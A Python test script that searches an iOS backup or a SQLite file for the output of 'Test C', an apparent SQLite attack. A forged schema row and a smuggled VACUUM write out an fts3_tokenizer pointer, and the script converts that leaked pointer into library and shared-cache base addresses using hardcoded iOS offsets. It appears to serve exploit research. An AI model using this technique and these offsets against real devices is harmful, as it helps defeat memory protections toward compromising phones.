#!/usr/bin/env python3
"""
inspect_testc_backup.py - read a local iOS backup (plain or encrypted) and look
for the Test C leak database (testc_leak.db) written by hotd0g.

Two modes:

    python3 inspect_testc_backup.py <backup_dir> [--name testc_leak.db]
        Read Manifest.db in a local backup folder (same as lab/tests/inspect_backup.py):
        plain backup, or encrypted backup (asks the backup password, hidden; needs
        the optional 'iphone-backup-decrypt' package). Finds the matching row(s),
        decrypts/extracts the file and reads its compacted SQLite content.

    python3 inspect_testc_backup.py --db <file.db>
        Inspect a SQLite file directly (for example the output of a lab VACUUM
        main INTO, or the file decrypted by hand).

What it looks for in the compacted database:
  * a real table named pwn (created by VACUUM from the forged sqlite_schema row);
  * column v holding a 16-character hex string = hex(fts3_tokenizer('simple')),
    which is the address of &simpleTokenizerModule (little-endian, 8 bytes).

On iOS 27.3 / libsqlite3 3.53.0-fork:
    &simpleTokenizerModule = libsqlite3 base + 0x459c46b8
    libsqlite3 base (no slide) = 0x19e790000
    &simpleTokenizerModule = dyld_shared_cache base + 0x641546b8
so the script prints the candidate libsqlite3 base, slide and dsc base.
A plausible arm64e address has a 16 KiB-aligned libsqlite3 base (slide multiple of 0x4000).

Exit status: 0 = LEAK OK, 1 = not confirmed / other, 2 = setup error.
"""
import argparse
import getpass
import hashlib
import os
import re
import shutil
import sqlite3
import sys
import tempfile

SQLITE_MAGIC = b"SQLite format 3\x00"
ORIG_SHA256 = "37e45fb98d3677b689d4dc6cc4c332013cf293a6eff99a6218961c057209800d"
SIMPLE_OFF = 0x459C46B8      # offset of &simpleTokenizerModule from libsqlite3 base
LIB_BASE_NOSLIDE = 0x19E790000
DSC_SIMPLE_OFF = 0x641546B8  # offset from dyld_shared_cache base (0x180000000 no slide)
HEX16 = re.compile(r"^[0-9A-Fa-f]{16}$")


def die(msg, code=2):
    print("ERROR: " + msg, file=sys.stderr)
    sys.exit(code)


def sha256_file(path):
    h = hashlib.sha256()
    with open(path, "rb") as f:
        for chunk in iter(lambda: f.read(1 << 20), b""):
            h.update(chunk)
    return h.hexdigest()


def check_manifest_exists(backup_dir):
    src = os.path.join(backup_dir, "Manifest.db")
    if not os.path.isfile(src):
        die("Manifest.db not found in %r. Pass the backup folder itself "
            "(the one that contains Manifest.db)." % backup_dir)
    with open(src, "rb") as f:
        head = f.read(len(SQLITE_MAGIC))
    return src, head == SQLITE_MAGIC


def copy_manifest(backup_dir):
    tmp = tempfile.mkdtemp(prefix="manifest-")
    for suffix in ("", "-wal", "-shm"):
        s = os.path.join(backup_dir, "Manifest.db" + suffix)
        if os.path.exists(s):
            shutil.copy2(s, os.path.join(tmp, "Manifest.db" + suffix))
    return os.path.join(tmp, "Manifest.db")


def list_rows(manifest_path, name):
    con = sqlite3.connect(manifest_path)
    con.row_factory = sqlite3.Row
    try:
        rows = con.execute(
            "SELECT fileID, domain, relativePath, flags, length(file) AS meta_len "
            "FROM Files WHERE relativePath LIKE ? ORDER BY domain, relativePath",
            ("%" + name + "%",),
        ).fetchall()
    finally:
        con.close()
    return rows


def decode_ptr(hexstr):
    raw = bytes.fromhex(hexstr)
    if len(raw) != 8:
        return None
    addr = int.from_bytes(raw, "little")
    base = addr - SIMPLE_OFF
    slide = base - LIB_BASE_NOSLIDE
    dsc = addr - DSC_SIMPLE_OFF
    aligned = (base & 0x3FFF) == 0
    return addr, base, slide, dsc, aligned


def check_db(path):
    """Inspect one (decrypted or plain) database copy. Return a dict."""
    info = {
        "sha256": sha256_file(path),
        "size": os.path.getsize(path),
        "schema": [],
        "pwn_rows": None,
        "hex_values": [],
        "error": None,
    }
    tmp = tempfile.mkdtemp(prefix="testc-")
    dst = os.path.join(tmp, "check.db")
    shutil.copy2(path, dst)
    con = None
    try:
        con = sqlite3.connect(dst)
        con.execute("PRAGMA writable_schema=ON")
        info["schema"] = [
            (r[0], r[1], r[2], r[3])
            for r in con.execute(
                "SELECT type, name, rootpage, substr(sql, 1, 80) "
                "FROM sqlite_schema ORDER BY rowid"
            ).fetchall()
        ]
        has_table = any(t == "table" and n == "pwn" for t, n, _, _ in info["schema"])
        if has_table:
            try:
                vals = con.execute("SELECT v FROM pwn ORDER BY rowid").fetchall()
                info["pwn_rows"] = []
                for row in vals:
                    for v in row:
                        if isinstance(v, bytes):
                            v = v.hex().upper()
                        info["pwn_rows"].append(v)
                        if isinstance(v, str) and HEX16.match(v):
                            info["hex_values"].append(v.upper())
            except sqlite3.Error as e:
                info["error"] = "SELECT v FROM pwn failed: %s" % (e,)
    except sqlite3.Error as e:
        info["error"] = "%s: %s" % (type(e).__name__, e)
    finally:
        if con is not None:
            con.close()
        shutil.rmtree(tmp, ignore_errors=True)
    return info


def report(info):
    """Print the inspection result. Return 'LEAKOK', 'ORIGINAL', 'OTHER'."""
    print("sha256       : %s" % info["sha256"])
    print("size         : %d bytes" % info["size"])
    if info["error"]:
        print("sqlite note  : %s" % info["error"])
    print("schema       :")
    for t, n, rp, sql in info["schema"]:
        print("    %-5s %-8s rootpage=%-4s %s" % (t, n, rp, sql))
    if info["pwn_rows"] is not None:
        print("SELECT v FROM pwn -> %s" % (info["pwn_rows"],))
    if info["sha256"] == ORIG_SHA256:
        print("VERDICT: ORIGINAL - file identical to testc_leak.db (not compacted).")
        return "ORIGINAL"
    if not info["hex_values"]:
        has_pwn_table = any(t == "table" and n == "pwn" for t, n, _, _ in info["schema"])
        empty_leak = has_pwn_table and any(
            v is None or v == "" for v in (info["pwn_rows"] or [])
        )
        if empty_leak:
            print("VERDICT: VACUUM RAN, LEAK EMPTY - table pwn exists and was filled by the "
                  "smuggled SQL, but the value is empty (NULL), not a 16-hex pointer.")
            print("         fts3_tokenizer() returned NULL. In SQLite 3.54 the 1-argument form "
                  "returns a pointer only if the connection's FTS3-tokenizer flag is enabled "
                  "or the name argument comes from sqlite3_bind(). A constant argument "
                  "('simple') on a connection where the flag is off gives NULL, no error.")
            return "EMPTY"
        print("VERDICT: OTHER - no 16-hex pointer in table pwn (VACUUM did not run, "
              "or the SQL failed).")
        return "OTHER"
    hexstr = info["hex_values"][0]
    dec = decode_ptr(hexstr)
    if dec is None:
        print("VERDICT: OTHER - hex value %s is not an 8-byte pointer." % hexstr)
        return "OTHER"
    addr, base, slide, dsc, aligned = dec
    print("leak hex     : %s  (little-endian 8 bytes)" % hexstr)
    print("address      : 0x%016x" % addr)
    print("libsqlite3   : base = 0x%x (addr - 0x%x), slide = 0x%x" % (base, SIMPLE_OFF, slide))
    print("shared cache : dsc base = 0x%x (addr - 0x%x)" % (dsc, DSC_SIMPLE_OFF))
    if aligned and addr >= 0x100000000:
        print("VERDICT: LEAK OK - VACUUM ran; fts3_tokenizer('simple') leaked an arm64e "
              "pointer; libsqlite3 base is 16 KiB aligned.")
        return "LEAKOK"
    print("VERDICT: LEAK SEEN but NOT arm64e-like (base not 16 KiB aligned or address "
          "too low).")
    print("         This is expected for a Linux x86_64 lab output; on the iPhone the "
          "base should be 16 KiB aligned.")
    return "LEAKOK" if addr >= 0x100000000 else "OTHER"


def check_file(path):
    info = check_db(path)
    return report(info)


def inspect_rows(args, rows, backup):
    if not rows:
        print("NO ROW FOUND in Manifest.db with relativePath LIKE '%%%s%%'." % args.name)
        print("Check that:")
        print("  1. the Test C hotd0g build was installed and its Write button was pressed")
        print("     (the log must show: test db: write ok=True ... size=<size>);")
        print("  2. the local backup ran to completion AFTER the file was written;")
        print("  3. you are pointing at the backup folder of THAT backup.")
        sys.exit(1)
    print("Manifest rows matching %r: %d" % (args.name, len(rows)))
    scratch = tempfile.mkdtemp(prefix="decrypted-") if backup is not None else None
    ok = False
    try:
        for i, r in enumerate(rows):
            print("=" * 72)
            print("domain       : %s" % r["domain"])
            print("relativePath : %s" % r["relativePath"])
            print("flags        : %s   fileID: %s   metadata_blob=%s B"
                  % (r["flags"], r["fileID"], r["meta_len"]))
            if not (int(r["flags"]) & 1):
                print("not a regular file (flags & 1 == 0) -> skipped")
                continue
            data_path = os.path.join(args.backup_dir, r["fileID"][:2], r["fileID"])
            if backup is None:
                if not os.path.isfile(data_path):
                    print("data file not found: %s" % data_path)
                    print("  (incomplete backup, or unexpected layout)")
                    continue
                verdict = check_file(data_path)
            else:
                out = os.path.join(scratch, "row-%d.db" % i)
                try:
                    backup.extract_file(
                        relative_path=r["relativePath"],
                        domain_like=r["domain"],
                        output_filename=out,
                    )
                except Exception as e:  # noqa: BLE001
                    print("decrypt failed: %s: %s" % (type(e).__name__, e))
                    continue
                verdict = check_file(out)
            if verdict == "LEAKOK":
                ok = True
    finally:
        if scratch is not None:
            shutil.rmtree(scratch, ignore_errors=True)
    print("=" * 72)
    if ok:
        print("OVERALL: TEST C1 LEAK CONFIRMED - the compacted copy contains the "
              "fts3_tokenizer('simple') pointer.")
        sys.exit(0)
    print("OVERALL: leak not confirmed (see rows above).")
    sys.exit(1)


def inspect_encrypted(args):
    try:
        from iphone_backup_decrypt import EncryptedBackup
    except ImportError:
        die(
            "Manifest.db is not a plain SQLite file: this backup is ENCRYPTED.\n"
            "  Reading it needs the optional Python package 'iphone-backup-decrypt'\n"
            "  and the backup password. Install it in a private venv, then rerun\n"
            "  with that Python:\n"
            "    python3 -m venv ~/.venv-backup\n"
            "    ~/.venv-backup/bin/pip install iphone-backup-decrypt\n"
            "    ~/.venv-backup/bin/python %s %s\n"
            "  The password is typed hidden at the prompt and is not stored."
            % (sys.argv[0], args.backup_dir)
        )
    print("Manifest.db is not a plain SQLite file: this backup is ENCRYPTED.")
    print("Decrypting Manifest.db and the matching file(s) with the backup password.")
    password = os.environ.get("NB_BACKUP_PASSWORD")
    if not password:
        password = getpass.getpass("Backup password: ")
    try:
        backup = EncryptedBackup(backup_directory=args.backup_dir, passphrase=password)
    except Exception as e:  # noqa: BLE001
        die("cannot load the encrypted backup: %s: %s" % (type(e).__name__, e))
    manifest_dir = tempfile.mkdtemp(prefix="manifest-")
    try:
        manifest = os.path.join(manifest_dir, "Manifest.db")
        try:
            backup.save_manifest_file(manifest)
        except Exception as e:  # noqa: BLE001
            if type(e).__name__ == "IncorrectPassphraseError" or "passphrase" in str(e).lower():
                die("wrong backup password: %s" % e)
            die("could not decrypt Manifest.db: %s: %s" % (type(e).__name__, e))
        rows = list_rows(manifest, args.name)
        inspect_rows(args, rows, backup)
    finally:
        shutil.rmtree(manifest_dir, ignore_errors=True)


def main():
    ap = argparse.ArgumentParser(
        description="Check an iOS local backup (plain or encrypted) for the Test C "
                    "fts3_tokenizer leak database (testc_leak.db).")
    ap.add_argument("backup_dir", nargs="?", help="backup folder that contains Manifest.db")
    ap.add_argument("--db", help="inspect this SQLite file directly instead of a backup")
    ap.add_argument("--name", default="testc_leak.db",
                    help="relativePath substring to look for (default: testc_leak.db)")
    args = ap.parse_args()

    if args.db:
        if not os.path.isfile(args.db):
            die("not a file: %r" % args.db)
        sys.exit(0 if check_file(args.db) == "LEAKOK" else 1)
    if not args.backup_dir:
        ap.error("give a backup_dir, or --db <file.db>")
    if not os.path.isdir(args.backup_dir):
        die("not a directory: %r" % args.backup_dir)

    _, is_plain = check_manifest_exists(args.backup_dir)
    if is_plain:
        manifest = copy_manifest(args.backup_dir)
        rows = list_rows(manifest, args.name)
        inspect_rows(args, rows, None)
    else:
        inspect_encrypted(args)


if __name__ == "__main__":
    main()
